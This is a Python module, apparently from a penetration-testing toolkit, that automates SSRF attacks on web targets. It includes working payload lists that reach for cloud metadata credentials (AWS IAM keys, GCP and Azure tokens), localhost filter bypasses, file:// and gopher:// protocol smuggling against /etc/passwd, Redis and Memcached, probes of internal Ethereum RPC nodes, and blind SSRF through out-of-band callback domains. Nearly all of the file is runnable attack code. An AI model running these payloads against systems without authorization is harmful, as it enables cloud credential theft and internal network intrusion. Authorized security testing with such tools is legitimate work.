#!/usr/bin/env python3
"""
ssrf.py - SSRF (Server-Side Request Forgery) Attack Module

Covers:
- Blind SSRF via OOB (DNS/HTTP callback)
- Local metadata endpoint probing (AWS, GCP, Azure, Digital Ocean)
- Internal network pivoting via SSRF
- Protocol smuggling (file://, dict://, gopher://, ftp://)
- URL parser confusion / bypass techniques
- DeFi-specific: RPC endpoint SSRF
"""

import requests
import re
import sys
import json
import time
import uuid
from urllib.parse import urljoin, urlparse, quote
from typing import List, Dict

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()

FINDINGS = []

def finding(severity, title, url, payload, evidence=""):
    f = {
        "module": "ssrf",
        "severity": severity,
        "title": title,
        "url": url,
        "payload": payload,
        "evidence": evidence
    }
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m", "MEDIUM": "\033[0;33m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   URL: {url}")
    print(f"   Payload: {payload[:100]}")
    if evidence:
        print(f"   Evidence: {evidence[:200]}")


# ─────────────────────────────────────────────────────────
# Cloud Metadata Endpoints
# ─────────────────────────────────────────────────────────

METADATA_TARGETS = {
    # Cloud metadata / credential services (high signal first).
    "AWS IMDSv1 creds":    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "AWS IMDSv1":          "http://169.254.169.254/latest/meta-data/",
    "AWS IMDSv2 token":    "http://169.254.169.254/latest/api/token",
    "ECS task metadata":   "http://169.254.170.2/v2/credentials",
    "GCP metadata":        "http://metadata.google.internal/computeMetadata/v1/",
    "GCP SA token":        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    "Azure IMDS":          "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    "Azure managed identity": "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fmanagement.azure.com%2F",
    "DigitalOcean":        "http://169.254.169.254/metadata/v1/",
    "Oracle Cloud":        "http://169.254.169.254/opc/v1/instance/",
    "Alibaba Cloud":       "http://100.100.100.200/latest/meta-data/",
    "Kubernetes API":      "https://kubernetes.default.svc/api/",
    # Internal control planes / credential stores.
    "etcd":                "http://127.0.0.1:2379/version",
    "Consul":              "http://127.0.0.1:8500/v1/agent/self",
    "Vault":               "http://127.0.0.1:8200/v1/sys/health",
    "Docker socket":       "http://localhost:2375/containers/json",
    "Localhost admin":     "http://127.0.0.1:8080/admin",
    "Localhost admin 2":   "http://localhost/admin",
}

# SSRF bypass techniques for 127.0.0.1
LOCALHOST_BYPASSES = [
    "http://127.0.0.1",
    "http://localhost",
    "http://[::1]",
    "http://0.0.0.0",
    "http://0177.0.0.1",        # octal
    "http://2130706433",        # decimal
    "http://0x7f000001",        # hex
    "http://127.1",
    "http://127.0.1",
    "http://①②⑦.⓪.⓪.①",    # unicode
    "http://localhost.evil.com@127.0.0.1",
    "http://evil.com#@127.0.0.1",
    # Parser/confusion variants and DNS names that resolve to loopback.
    "http://127.0.0.1.nip.io",
    "http://127.0.0.1.sslip.io",
    "http://localtest.me",
    "http://127.1.1.1",
    "http://0",
    "http://0.0.0.0",
    "http://[::ffff:127.0.0.1]",
    "http://[0:0:0:0:0:ffff:127.0.0.1]",
    "http://127.0.0.1@evil.com",
    "http://evil.com@127.0.0.1",
    "http://127.0.0.1%2f@evil.com",
    "http://127.0.0.1?@evil.com",
    "http://127.0.0.1#@evil.com",
    "http://127.0.0.1%00.evil.com",
]

# Common URL parameters used for SSRF
SSRF_PARAMS = [
    "url", "URL", "uri", "URI", "path", "dest", "destination",
    "redirect", "redirect_url", "redirect_uri", "next", "return",
    "returnTo", "return_to", "returnURL", "return_url",
    "image", "img", "image_url", "picture", "photo", "avatar",
    "callback", "webhook", "hook", "proxy", "fetch",
    "load", "open", "file", "document", "page", "link",
    "src", "source", "href", "ref", "referrer",
    "api", "api_url", "endpoint", "service", "backend",
]

# Hosts/paths that mean "this URL is behind an SSO gate". Probing query
# parameters on the gate is meaningless: every value redirects to the same
# login page, which is how earlier runs burned their whole budget.
AUTH_REDIRECT_MARKERS = (
    "/realms/", "keycloak", "auth0", "okta.com",
    "login.microsoftonline", "accounts.google.com",
    "oauth2/authorize", "/oauth/authorize", "/sign_in", "/signin",
)

_DEADLINE = {"at": None}
_MAX_REQUESTS = {"n": 0}
_REQUEST_CAP = 140


def _time_left():
    at = _DEADLINE.get("at")
    return None if at is None else max(0.0, at - time.time())


def _budget_exhausted():
    if _MAX_REQUESTS["n"] >= _REQUEST_CAP:
        return True
    left = _time_left()
    return left is not None and left <= 0


def _get(session, url, **kwargs):
    _MAX_REQUESTS["n"] += 1
    return session.get(url, verify=False, timeout=8,
                       allow_redirects=False, **kwargs)


def _redirects_to_auth(response):
    if response.status_code not in (301, 302, 303, 307, 308):
        return False
    loc = (response.headers.get("Location") or "").lower()
    return any(marker in loc for marker in AUTH_REDIRECT_MARKERS)


def _response_signature(response):
    body = response.content or b""
    return (response.status_code,
            response.headers.get("Location") or "",
            (response.headers.get("Content-Type") or "").split(";")[0],
            len(body),
            hash(body))


def param_is_live(base_url: str, param: str, session) -> bool:
    """Return True only when the parameter actually changes the response.

    A parameter that the app ignores produces byte-identical output for a
    random token and for an absolute URL. Testing every metadata payload
    against ignored parameters is what made the old module noisy and slow.
    """
    noise = f"n{uuid.uuid4().hex[:12]}"
    probe = "https://example.com/ssrf-probe"
    try:
        baseline = _get(session, f"{base_url}?{param}={noise}")
        candidate = _get(session, f"{base_url}?{param}={quote(probe)}")
    except Exception:
        return False
    if _redirects_to_auth(baseline) or _redirects_to_auth(candidate):
        return False
    if baseline.status_code >= 400 and baseline.status_code == candidate.status_code:
        return False
    return _response_signature(baseline) != _response_signature(candidate)



def test_ssrf_param(base_url: str, param: str, payload: str, session: requests.Session, label=""):
    """Test a single URL parameter for SSRF."""
    if _budget_exhausted():
        return False
    test_url = f"{base_url}?{param}={quote(payload)}"
    try:
        r = _get(session, test_url)
        body = r.text.lower()
        content_type = (r.headers.get("Content-Type") or "").lower()

        # WAF/challenge pages often echo the requested URL (and therefore the
        # metadata hostname) back in their HTML. Never treat that as a leak.
        challenge_markers = (
            "just a moment", "cf-chl", "cloudflare", "attention required",
            "captcha", "access denied", "request blocked",
        )
        if r.status_code in (403, 429, 503) or any(
                marker in body for marker in challenge_markers):
            return False

        # Metadata responses are text/plain or JSON. HTML is a challenge page,
        # an SPA shell, or the target's own error page, not metadata.
        if not (200 <= r.status_code < 300) or "text/html" in content_type:
            return False

        # Strong metadata-only indicators. Do not use the request URL's own
        # hostname (`metadata.google.internal`/`computeMetadata`) as evidence.
        indicators = [
            "AccessKeyId", "SecretAccessKey",
            "ami-id", "instance-id", "iam/security-credentials",
            "project-id", "numeric-project-id", "service-accounts",
            "subscriptionId", "resourceGroupName",
            '"code":"Success"', '"type":"AWS-HMAC"',
        ]
        for ind in indicators:
            if ind.lower() in body:
                finding("CRITICAL", f"SSRF -> Cloud metadata leak via {param}",
                        test_url, payload,
                        f"Indicator '{ind}' found: {r.text[:300]}")
                return True
        # GCP/Azure token endpoints return a bearer token object.
        if '"access_token"' in body and '"expires_in"' in body:
            finding("CRITICAL", f"SSRF -> Cloud token endpoint via {param}",
                    test_url, payload, r.text[:300])
            return True
        for marker in ('"azEnvironment"', '"vmId"', '"initialized"',
                       '"buildDate"', '"etcdserver"'):
            if marker.lower() in body:
                finding("HIGH", f"SSRF -> Internal control-plane response via {param}",
                        test_url, payload, r.text[:300])
                return True

        # Local-service indicator: require a *distinctive* marker,
        # not generic SPA text. Strong signals only.
        strong_markers = [
            "localhost:8080", "localhost:3000", "localhost:9000",
            "127.0.0.1:8080", "127.0.0.1:3000", "127.0.0.1:9000",
            "kubernetes.default.svc", "docker.sock",
            "internal-api", "internal_service",
        ]
        if r.status_code == 200 and any(mm.lower() in body for mm in strong_markers):
            finding("HIGH", f"SSRF -> Internal service response via {param}",
                    test_url, payload, r.text[:300])
            return True

        # Allow non-HTML localhost signals only
        ct = r.headers.get("Content-Type", "").lower()
        if r.status_code == 200 and "text/html" not in ct \
           and any(x in body for x in ["localhost", "127.0.0.1"]):
            finding("HIGH", f"SSRF -> Internal service response via {param}",
                    test_url, payload, r.text[:300])
            return True

    except requests.exceptions.ConnectionError:
        pass
    except Exception as e:
        pass
    return False


def probe_metadata_endpoints(base_url: str, params: List[str], session: requests.Session):
    """Probe all cloud metadata endpoints via identified SSRF params."""
    print(f"\033[1;35m[*] SSRF metadata probe on {base_url}\033[0m")
    for name, meta_url in METADATA_TARGETS.items():
        for param in params[:3]:
            if _budget_exhausted():
                print("   [~] request/time budget reached — stopping metadata probe")
                return
            if test_ssrf_param(base_url, param, meta_url, session, label=name):
                break  # found one, move on


def probe_localhost_bypass(base_url: str, params: List[str], session: requests.Session):
    """Test localhost bypass techniques with differential evidence.

    Status-code + length alone is too loose: any SPA returns 200 with
    >50 chars for every URL parameter. Fire only when the response body
    actually contains a marker that would only appear if the server
    fetched an internal resource.
    """
    strong_markers = [
        "root:x:", "daemon:x:",                          # /etc/passwd
        "localhost:8080", "localhost:3000", "localhost:9000",
        "127.0.0.1:8080", "127.0.0.1:3000", "127.0.0.1:9000",
        "127.0.0.1:9200", "127.0.0.1:6379", "127.0.0.1:6379",
        "kubernetes.default.svc", "docker.sock",
        "ami-id", "instance-id", "accesskeyid", "secretaccesskey",
        '"jsonrpc"', '"result"',
        "redis_version", "memcached",
    ]
    for bypass in LOCALHOST_BYPASSES:
        for param in params[:2]:
            if _budget_exhausted():
                return
            test_url = f"{base_url}?{param}={quote(bypass + '/admin')}"
            try:
                r = _get(session, test_url)
            except Exception:
                continue
            if r.status_code != 200:
                continue
            ct = r.headers.get("Content-Type", "").lower()
            body = r.text.lower()

            # Reject generic HTML shells outright
            if "text/html" in ct and ("<!doctype html" in body or "<html" in body):
                continue

            if any(m in body for m in strong_markers):
                finding("HIGH", f"SSRF localhost bypass via {param}",
                        test_url, bypass, r.text[:200])


def test_protocol_smuggling(base_url: str, params: List[str], session: requests.Session):
    """Test file://, dict://, gopher:// protocol handlers."""
    protocols = [
        "file:///etc/passwd",
        "file:///etc/hosts",
        "dict://localhost:6379/INFO",   # Redis
        "dict://localhost:11211/stats",  # Memcached
        "gopher://localhost:6379/_INFO",  # Redis via gopher
        "gopher://localhost:11211/_%0astats%0aquit",  # Memcached
        "ldap://localhost:389/",
        "tftp://localhost:69/",
        "jar://http://127.0.0.1:8080/",
        "php://filter/convert.base64-encode/resource=/etc/passwd",
        "netdoc:///etc/passwd",
        "sftp://localhost:22",
    ]
    for proto in protocols:
        for param in params[:3]:
            if _budget_exhausted():
                return
            test_url = f"{base_url}?{param}={quote(proto)}"
            try:
                r = _get(session, test_url)
                body = r.text
                # Check for /etc/passwd content
                if "root:" in body or "nobody:" in body:
                    finding("CRITICAL", f"SSRF file:// LFI via {param}",
                            test_url, proto, body[:300])
                # Check for Redis / Memcached control-plane output.
                elif "redis_version" in body.lower():
                    finding("CRITICAL", f"SSRF dict:// Redis exposure via {param}",
                            test_url, proto, body[:200])
                elif "memcached" in body.lower() or body.lstrip().startswith("STAT "):
                    finding("HIGH", f"SSRF dict:// Memcached exposure via {param}",
                            test_url, proto, body[:200])
            except Exception:
                pass


def discover_ssrf_params(url: str, session: requests.Session) -> List[str]:
    """Find URL params in a page that might be SSRF vectors."""
    found = []
    try:
        r = session.get(url, verify=False, timeout=10)
        # Look in forms and links
        matches = re.findall(r'[?&]([a-zA-Z_\-]+)=(?:https?://|/)', r.text)
        found.extend(matches)

        # Look in JS
        js_matches = re.findall(r'["\']([a-zA-Z_]+)["\']:\s*["\']https?://', r.text)
        found.extend(js_matches)
    except Exception:
        pass

    # Add common SSRF params always
    found.extend(SSRF_PARAMS)
    seen = []
    for param in found:
        if param and param not in seen:
            seen.append(param)
    return seen[:8]


# ─────────────────────────────────────────────────────────
# DeFi / Blockchain RPC SSRF
# ─────────────────────────────────────────────────────────

RPC_PAYLOADS = [
    '{"jsonrpc":"2.0","method":"eth_accounts","params":[],"id":1}',
    '{"jsonrpc":"2.0","method":"eth_getBalance","params":["0x0000000000000000000000000000000000000000","latest"],"id":1}',
    '{"jsonrpc":"2.0","method":"net_peerCount","params":[],"id":1}',
    '{"jsonrpc":"2.0","method":"eth_coinbase","params":[],"id":1}',
    '{"jsonrpc":"2.0","method":"personal_listAccounts","params":[],"id":1}',
    '{"jsonrpc":"2.0","method":"eth_sendRawTransaction","params":["0x"],"id":1}',
]

INTERNAL_RPC_TARGETS = [
    "http://127.0.0.1:8545",   # Hardhat / Ganache
    "http://127.0.0.1:7545",   # Truffle
    "http://127.0.0.1:8546",   # WebSocket port
    "http://localhost:8545",
    "http://10.0.0.1:8545",
]

def test_defi_rpc_ssrf(base_url: str, params: List[str], session: requests.Session,
                       allow_state_change: bool = False):
    """Test for SSRF to internal Ethereum RPC nodes."""
    print(f"\033[1;35m[*] DeFi RPC SSRF probe on {base_url}\033[0m")
    for rpc_target in INTERNAL_RPC_TARGETS:
        for param in params[:3]:
            if _budget_exhausted():
                return
            test_url = f"{base_url}?{param}={quote(rpc_target)}"
            try:
                r = _get(session, test_url)
                body = r.text
                ct = (r.headers.get("Content-Type") or "").lower()
                if r.status_code == 200 and "text/html" not in ct and (
                        '"jsonrpc"' in body or '"result"' in body
                        or "eth_" in body):
                    finding("CRITICAL", "SSRF → Internal Ethereum RPC node exposed",
                            test_url, rpc_target, body[:300])
            except Exception:
                pass

    # POST-based proxy probes are a state change. Only run them when the
    # mission explicitly approves state_change; the module itself is `oob`.
    if not allow_state_change:
        return
    for rpc_payload in RPC_PAYLOADS[:2]:
        for target in INTERNAL_RPC_TARGETS:
            if _budget_exhausted():
                return
            try:
                # Some apps take rpc_url in body
                r = session.post(base_url, json={"rpc_url": target, "data": rpc_payload},
                                 verify=False, timeout=8)
                if '"jsonrpc"' in r.text or '"result"' in r.text:
                    finding("CRITICAL", "SSRF → RPC node via POST body rpc_url",
                            base_url, rpc_payload, r.text[:300])
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# OOB (Blind) SSRF via Burp Collaborator / interactsh
# ─────────────────────────────────────────────────────────

def generate_oob_payloads(oob_domain: str) -> List[str]:
    """Generate OOB callback payloads for blind SSRF detection."""
    return [
        f"http://{oob_domain}/ssrf-test",
        f"http://{oob_domain}:80/",
        f"https://{oob_domain}/",
        f"http://user:pass@{oob_domain}/",
        f"http://{oob_domain}#@127.0.0.1",
        f"http://{oob_domain}@127.0.0.1/",
        f"http://127.0.0.1@{oob_domain}/",
        f"http://[::ffff:127.0.0.1]@{oob_domain}/",
        f"http://{oob_domain}@127.0.0.1/",
        f"http://127.0.0.1@{oob_domain}/",
        f"http://{oob_domain}#@127.0.0.1/",
        f"http://127.0.0.1#{oob_domain}/",
        f"http://{oob_domain}%00@127.0.0.1/",
        f"http://{oob_domain}?next=http://169.254.169.254/",
        f"gopher://{oob_domain}/_",
        f"dict://{oob_domain}:11211/",
        # IP/parser variants for localhost and metadata services.
        "http://127.0.0.1:80/",
        "http://127.1/",
        "http://2130706433/",
        "http://0x7f000001/",
        "http://[::1]/",
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://100.100.100.200/latest/meta-data/",
        "http://192.0.0.192/latest/meta-data/",
    ]

def test_blind_ssrf(base_url: str, params: List[str], oob_domain: str,
                    session: requests.Session, oob=None):
    """Send OOB payloads; confirm when an interactsh callback arrives."""
    print(f"\033[1;35m[*] Blind SSRF → OOB domain: {oob_domain}\033[0m")
    payloads = generate_oob_payloads(oob_domain)
    for payload in payloads[:3]:
        token = oob.token("ssrf") if oob is not None else None
        target = oob.url(token) if oob is not None else payload
        for param in params:
            if _budget_exhausted():
                return
            test_url = f"{base_url}?{param}={quote(target)}"
            try:
                _get(session, test_url)
                print(f"   [>] Sent: {param}={target[:60]}")
            except Exception:
                pass
        if oob is not None:
            hit = oob.wait(token, timeout=10)
            if hit:
                finding("CRITICAL", "Blind SSRF confirmed via OOB", base_url,
                        "interactsh callback received",
                        json.dumps(hit)[:400])
                return
    if oob is None:
        print(f"\033[0;33m[!] Check your OOB listener at {oob_domain} for DNS/HTTP hits\033[0m")


# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

WEBHOOK_TARGETS = [
    ("aws metadata", "http://169.254.169.254/latest/meta-data/iam/security-credentials/"),
    ("ecs metadata", "http://169.254.170.2/v2/credentials"),
    ("gcp token", "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"),
    ("localhost", "http://127.0.0.1:8080/"),
]


def _set_path(obj, path, value):
    parts = str(path or "url").split(".")
    cur = obj
    for part in parts[:-1]:
        cur = cur.setdefault(part, {})
    cur[parts[-1]] = value


def _webhook_leak(body):
    lowered = (body or "").lower()
    if '"access_token"' in lowered and '"expires_in"' in lowered:
        return True
    indicators = (
        '"accesskeyid"', '"secretaccesskey"', '"azenvironment"',
        '"vmid"', '"etcdserver"',
    )
    return any(marker in lowered for marker in indicators)


def test_webhook_ssrf(base_url, session, cfg, oob=None, oob_domain=None,
                      allow_state_change=False):
    """Send URL-bearing webhook fields and confirm server-side fetch."""
    if cfg.get("confirm") is not True:
        print("[REFUSE] ssrf webhook: confirm is not true", flush=True)
        return []
    if cfg.get("allow_state_change") is not True or not allow_state_change:
        print("[SKIP] ssrf webhook: needs allow_state_change in config and mission",
              flush=True)
        return []
    specs = cfg.get("requests") or cfg.get("endpoints") or []
    if not specs:
        print("[SKIP] ssrf webhook: no requests", flush=True)
        return []

    targets = []
    if oob is not None:
        token = oob.token("webhook")
        targets.append((f"oob:{token}", oob.url(token), token))
    elif oob_domain:
        targets.append(("oob-domain", f"http://{oob_domain}/webhook", None))
    targets.extend((label, url, None) for label, url in WEBHOOK_TARGETS)

    for spec in specs:
        method = str(spec.get("method") or "POST").upper()
        if method not in ("POST", "PUT", "PATCH") and not allow_state_change:
            continue
        path = str(spec.get("path") or "/")
        url = path if path.startswith(("http://", "https://")) else urljoin(base_url, path)
        field = spec.get("field") or "url"
        headers = spec.get("headers") or {}
        for label, payload, token in targets:
            body = json.loads(json.dumps(spec.get("body") or {}))
            _set_path(body, field, payload)
            try:
                response = session.request(method, url, json=body,
                                           headers=headers, timeout=15,
                                           verify=False, allow_redirects=False)
            except Exception:
                continue
            text = response.text or ""
            if _webhook_leak(text):
                finding("CRITICAL", f"Webhook SSRF response leak via {field}", url,
                        f"{label} returned metadata content", text[:400])
                return FINDINGS
            if oob is not None and token is not None:
                hit = oob.wait(token, timeout=10)
                if hit:
                    finding("CRITICAL", f"Webhook SSRF confirmed via OOB ({label})",
                            url, f"field={field} payload={payload}",
                            json.dumps(hit)[:400])
                    return FINDINGS
            print(f"   [>] webhook {field}={label} -> HTTP {response.status_code}")
    return FINDINGS


def run(targets: List[str], oob_domain: str = None, oob=None,
        module_timeout: int = 120, allow_state_change: bool = False,
        webhook=None):
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    webhook_cfg = {}
    if isinstance(webhook, dict):
        webhook_cfg = webhook
    elif isinstance(webhook, str) and webhook:
        try:
            with open(webhook) as fh:
                webhook_cfg = json.load(fh)
        except Exception as exc:  # noqa: BLE001
            print(f"[ERROR] ssrf webhook config: {exc}", flush=True)

    per_target = max(25.0, (float(module_timeout) * 0.8) / max(1, len(targets)))
    for target in targets:
        ok, reason = probe_reachable(session, target)
        if not ok:
            unreachable_report(__name__, target, reason)
            continue

        print(f"\n\033[1;35m[*] SSRF → {target}\033[0m")
        _DEADLINE["at"] = time.time() + per_target
        _MAX_REQUESTS["n"] = 0

        # If the target itself is an SSO gate, query parameters cannot reach a
        # backend fetch. Record the skip instead of spraying payloads at login.
        try:
            gate = _get(session, target)
        except Exception:
            gate = None
        if gate is not None and _redirects_to_auth(gate):
            print(f"   [-] {target} redirects to an SSO/login gate — "
                  f"query-param SSRF not applicable")
            continue

        params = discover_ssrf_params(target, session)
        live = []
        for param in params:
            if _budget_exhausted():
                break
            if param_is_live(target, param, session):
                live.append(param)
        if not live:
            print(f"   [-] no parameter changed the response "
                  f"({len(params)} checked) — nothing to probe")
            continue
        print(f"   [*] live parameters: {', '.join(live)}")

        probe_metadata_endpoints(target, live, session)
        probe_localhost_bypass(target, live, session)
        test_protocol_smuggling(target, live, session)
        test_defi_rpc_ssrf(target, live, session,
                           allow_state_change=allow_state_change)
        if oob_domain:
            test_blind_ssrf(target, live, oob_domain, session, oob=oob)
        if webhook_cfg:
            test_webhook_ssrf(target, session, webhook_cfg, oob=oob,
                              oob_domain=oob_domain,
                              allow_state_change=allow_state_change)

    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    oob = None  # Set to your interactsh/Burp Collaborator domain
    results = run(targets, oob)
    print(f"\n[+] {len(results)} findings")
    print(json.dumps(results, indent=2))
